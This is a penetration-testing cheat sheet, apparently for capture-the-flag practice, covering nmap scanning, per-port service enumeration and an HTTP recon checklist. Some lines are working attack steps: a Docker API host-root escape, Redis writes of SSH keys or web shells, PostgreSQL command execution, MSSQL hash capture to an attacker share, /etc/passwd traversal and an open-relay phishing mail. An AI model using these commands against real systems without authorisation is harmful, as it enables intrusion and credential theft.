# Recon and per-service enumeration

> **What is going on.** Each open port is a program with a name and a version. Recon answers three questions per port: what is it exactly, can I talk to it without a password, and is this version known to be broken. Services you cannot see from outside (bound to 127.0.0.1) appear later, once you have a shell. Background: [00-concepts.md §2](00-concepts.md#2-network-basics-you-need), [§8](00-concepts.md#8-exploits-and-cves).

Variables: see [00-methodology.md](00-methodology.md).

## 1. Scanning

```bash
sudo nmap -Pn -p- --min-rate 3000 -oA scans/all $T                       # 1. every TCP port, fast
ports=$(grep -oP '\d+(?=/open)' scans/all.gnmap | paste -sd,)
sudo nmap -Pn -sC -sV -p $ports -oA scans/svc $T                         # 2. scripts + versions on open ports
sudo nmap -Pn -sU --top-ports 100 -oA scans/udp $T                       # 3. UDP (slow; start it in a second terminal)
sudo nmap -Pn -sV --script vulners -p $ports $T                          # CVE hints per version
sudo nmap -Pn -O --osscan-guess $T;   ping -c1 $T                        # TTL ≈ 64 Linux, ≈ 128 Windows, ≈ 255 network gear
nmap -sn 10.10.10.0/24 -oG - | awk '/Up/{print $2}'                      # host discovery
nmap -6 -Pn -p- <ipv6>                                                   # IPv6 often exposes more
# without nmap, from a foothold:
for p in 21 22 80 139 443 445 3306 3389 5985 8080; do (echo >/dev/tcp/$T/$p) 2>/dev/null && echo "$p open"; done
for i in $(seq 1 254); do (ping -c1 -W1 10.10.10.$i >/dev/null && echo 10.10.10.$i) & done; wait
```

Filtered/odd results: lower `--min-rate`, try `-sT`, `-f`, `--source-port 53`, or scan again after triggering port knocking.

## 2. Per-port table

| Port | Service | First commands | Look for |
|---|---|---|---|
| 21 | FTP | `ftp $T` (user `anonymous`, any pass) · `wget -m ftp://anonymous:x@$T` · `nmap --script ftp-anon -p21 $T` | anonymous read/**write** (is it the web root?), version (vsftpd 2.3.4, ProFTPD 1.3.5 `mod_copy`), `ls -la` for hidden files, switch to `binary`/`passive` |
| 22 | SSH | `ssh -v user@$T` · `nmap --script ssh-auth-methods,ssh2-enum-algos -p22 $T` | version → distro release; password auth allowed?; found keys (`chmod 600`); old OpenSSH user enum (< 7.7) |
| 23 | Telnet | `nc -nv $T 23` | banner, default creds |
| 25/465/587 | SMTP | `nc -nv $T 25` → `EHLO x`, `VRFY root`, `EXPN`, `RCPT TO` · `smtp-user-enum -M VRFY -U users.txt -t $T` · `nmap --script smtp-commands,smtp-enum-users -p25 $T` | user enumeration, open relay → send a phishing mail to a user/bot (`swaks --to u@dom --from me@x --server $T --attach f`) |
| 53 | DNS | `dig axfr @$T domain.tld` · `dig any @$T domain.tld` · `dig -x $T @$T` · `nmap --script dns-zone-transfer --script-args dns-zone-transfer.domain=domain.tld -p53 $T` | zone transfer → hidden vhosts; then subdomain brute (`gobuster dns`) |
| 69/udp | TFTP | `tftp $T` → `get file` · `nmap -sU --script tftp-enum -p69 $T` | no listing: guess config/backup names |
| 79 | Finger | `finger @$T`, `finger root@$T` | usernames |
| 80/443/8080… | HTTP | see §3 | |
| 88 | Kerberos | it is a DC → [AD sheets](../../AD/README.md) | `nmap --script krb5-enum-users --script-args krb5-enum-users.realm=DOM -p88 $T` |
| 110/995, 143/993 | POP3/IMAP | `nc -nv $T 110` → `USER u`, `PASS p`, `LIST`, `RETR 1` · `curl -k 'imaps://$T/INBOX;UID=1' -u u:p` · `openssl s_client -connect $T:993` | mail with credentials once you have any password |
| 111 + 2049 | RPC/NFS | `rpcinfo -p $T` · `showmount -e $T` · `nmap --script nfs-showmount,nfs-ls -p111 $T` · `sudo mount -t nfs -o vers=3,nolock $T:/share /mnt/n` | readable homes/keys; `no_root_squash` → SUID shell ([03](03-linux-privesc.md)); UID spoofing: create a local user with the file owner's UID |
| 135/593 | MSRPC | `rpcclient -U '' -N $T` · `rpcdump.py $T` · `nxc smb $T` | endpoints, hostnames, extra interfaces (`IOXIDResolver`) |
| 139/445 | SMB | `smbclient -N -L //$T` · `smbclient //$T/share -N` → `recurse; prompt; mget *` · `nxc smb $T -u '' -p '' --shares` · `nxc smb $T -u guest -p '' --rid-brute` · `enum4linux-ng -A $T` · `nmap --script smb-os-discovery,smb-enum-shares,smb-vuln-ms17-010 -p445 $T` | null/guest shares, writable shares, usernames, OS version (MS17-010, MS08-067, Samba 3.0.20 `usermap_script`, Samba 3.5–4.6 SambaCry) |
| 161/udp | SNMP | `onesixtyone -c ~/SecLists/Discovery/SNMP/common-snmp-community-strings.txt $T` · `snmpwalk -v2c -c public $T` · `snmpwalk -v2c -c public $T NET-SNMP-EXTEND-MIB::nsExtendObjects` · `nmap -sU --script 'snmp-*' -p161 $T` | process list with **command-line passwords**, users, installed software, interfaces/IPv6, extend scripts (RCE with a write community) |
| 389/636/3268 | LDAP | `nmap --script ldap-rootdse -p389 $T` · `ldapsearch -x -H ldap://$T -s base namingcontexts` · `ldapsearch -x -H ldap://$T -b 'dc=x,dc=y'` | anonymous bind → users, `description`, `userPassword` |
| 512–514 | rexec/rlogin/rsh | `rlogin -l root $T` | trust relationships (`.rhosts`) |
| 873 | rsync | `rsync -av --list-only rsync://$T/` · `rsync -av rsync://$T/module ./loot/` | readable/writable modules (write `authorized_keys`) |
| 1433 | MSSQL | `mssqlclient.py user:pass@$T` (`-windows-auth` for domain) · `nmap --script ms-sql-info,ms-sql-ntlm-info -p1433 $T` · `nxc mssql $T -u sa -p ''` | `sa` weak password, `xp_cmdshell`, `xp_dirtree \\$ME\x` → hash, impersonation, linked servers |
| 1521 | Oracle TNS | `odat all -s $T` · `tnscmd10g status -h $T` | SID brute, default creds (`scott/tiger`), `odat utlfile`/`dbmsscheduler` |
| 2375/2376 | Docker API | `curl http://$T:2375/version` · `docker -H tcp://$T:2375 run -v /:/mnt --rm -it alpine chroot /mnt sh` | unauthenticated → root on the host |
| 3306 | MySQL | `mysql -h $T -u root -p --skip-ssl` · `nmap --script mysql-empty-password -p3306 $T` | empty root password, `SELECT LOAD_FILE('/etc/passwd')`, `INTO OUTFILE` web shell, UDF privesc when it runs as root |
| 3389 | RDP | `xfreerdp3 /v:$T /u:u /p:p /cert:ignore` · `nmap --script rdp-ntlm-info -p3389 $T` | hostname/domain leak, weak creds, BlueKeep on 2008/7 |
| 5432 | PostgreSQL | `psql -h $T -U postgres` | default `postgres:postgres`; superuser → `COPY (SELECT '') TO PROGRAM 'id'` / `COPY t FROM '/etc/passwd'` |
| 5900 | VNC | `vncviewer $T` · `nmap --script vnc-info -p5900 $T` | no auth; stored password files decrypt with a fixed DES key |
| 5985/5986 | WinRM | `evil-winrm -i $T -u u -p p` · `nxc winrm $T -u u -p p` | shell for *Remote Management Users* |
| 6379 | Redis | `redis-cli -h $T` → `INFO`, `CONFIG GET dir`, `KEYS *` | no auth → write `authorized_keys` / web shell / cron via `CONFIG SET dir` + `dbfilename` + `SAVE`; module load / replication RCE on 4.x–5.x |
| 8009 | AJP | `nmap --script ajp-headers,ajp-request -p8009 $T` | Ghostcat (Tomcat < 9.0.31): read `WEB-INF/web.xml`, include uploaded file |
| 8080/8443 | Tomcat / Jenkins / etc. | `/manager/html` (`tomcat:tomcat`, `tomcat:s3cret`, `admin:admin`) → deploy WAR · Jenkins `/script` → Groovy console | see [02](02-shells-and-transfers.md) for the WAR/Groovy shells |
| 9200 | Elasticsearch | `curl $T:9200/_cat/indices?v` · `curl "$T:9200/<index>/_search?size=1000&pretty"` | no auth → dump indices |
| 11211 | Memcached | `echo stats items \| nc -q1 $T 11211` → `stats cachedump <slab> 0` → `get <key>` | sessions, creds |
| 27017 | MongoDB | `mongosh $T` → `show dbs` | no auth |
| 623/udp | IPMI | `msf: auxiliary/scanner/ipmi/ipmi_dumphashes` | hash of any user without auth (hashcat 7300), cipher 0 |
| 3632 | distcc | `nmap --script distcc-cve2004-2687 -p3632 $T` | RCE |
| 10000 | Webmin | version → searchsploit | several unauth/auth RCEs |
| 5000/5001, 8000, 3000, 9000… | custom / dev servers | `curl -i`, `nc`, read the banner | Flask debug, Node, Portainer, PHP-FPM (9000), Gitea/Grafana (3000) |
| unknown | anything | `nc -nv $T port` then press Enter / send `HELP` · `curl -ik https://$T:port` · `nmap -sV --version-all -p port $T` | custom text protocols are usually the intended path |

## 3. HTTP checklist

```bash
curl -ikL http://$T/ | head -40                       # headers, redirect → hostname → /etc/hosts
echo "$T box.htb" | sudo tee -a /etc/hosts
# virtual hosts (filter the default response size with -fs)
ffuf -u http://$T/ -H 'Host: FUZZ.box.htb' -w ~/SecLists/Discovery/DNS/subdomains-top1million-5000.txt -fs <size>
# content
ffuf -u http://box.htb/FUZZ -w ~/SecLists/Discovery/Web-Content/raft-medium-directories.txt -e .php,.txt,.bak,.zip,.html -fc 404
gobuster dir -u http://box.htb/ -w ~/SecLists/Discovery/Web-Content/common.txt -x php,txt,bak -t 50
ffuf -u 'http://box.htb/page.php?FUZZ=../../../../etc/passwd' -w ~/SecLists/Discovery/Web-Content/burp-parameter-names.txt -fs <size>
nikto -h http://box.htb/
curl -s http://box.htb/ | grep -iE 'generator|powered|version|<!--|\.js|href='
openssl s_client -connect $T:443 </dev/null 2>/dev/null | openssl x509 -noout -text | grep -E 'Subject:|DNS:'
```

- Always: `robots.txt`, `sitemap.xml`, `/.git/HEAD` (→ `git-dumper`), `/.env`, `/server-status`, `/phpinfo.php`, `/backup*`, `/admin`, `/api`, `/swagger`, source comments, JS bundles.
- CMS: WordPress `wpscan --url … -e ap,u --api-token …` (plugins are the bug) · Joomla `/administrator/manifests/files/joomla.xml` · Drupal `/CHANGELOG.txt` (Drupalgeddon 2/3).
- Then pick the class in [Web/README.md](../../Web/README.md): LFI, SQLi, upload, SSTI, command injection, deserialization, SSRF.
- Authenticated admin panel → almost always an RCE feature: theme/plugin editor, file manager, template, backup restore, "run script", import.

Reference: [nmap notes](../02-reference/strix-nmap.md) · [nmap skill](../02-reference/codex-skills/nmap-advanced-network-scanning/SKILL.md).
